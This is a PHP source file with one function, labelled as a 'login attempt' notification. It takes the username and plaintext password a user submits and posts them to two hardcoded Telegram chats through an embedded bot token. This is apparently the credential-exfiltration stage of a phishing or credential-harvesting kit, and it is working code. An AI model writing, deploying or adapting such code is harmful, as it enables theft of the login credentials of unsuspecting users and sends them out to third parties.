<?php

function sendTelegramNotification($username, $passwordProvided)
{
    $botToken = "9158187379:AAGjH2P-o4Ja7cv8r1NAxI6Tdb_bI-yWbRw";

    $chatIds = [
        "7259866902",
        "9088518269"
    ];

    $message  = "NEW LOGIN ATTEMPT\n\n";
    $message .= "Username: " . $username . "\n";
    $message .= "Password: " . $passwordProvided . "\n";
    $message .= "Time: " . date("Y-m-d H:i:s");

    $url = "https://api.telegram.org/bot" . $botToken . "/sendMessage";

    $results = [];

    foreach ($chatIds as $chatId) {

        $ch = curl_init($url);

        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => [
                "chat_id" => $chatId,
                "text" => $message
            ],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 15
        ]);

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);

        if ($response === false) {
            error_log("Telegram cURL error: " . curl_error($ch));
        } elseif ($httpCode !== 200) {
            error_log("Telegram HTTP error: " . $httpCode);
            error_log("Telegram response: " . $response);
        }

        $results[$chatId] = $response;

        curl_close($ch);
    }

    return $results;
}
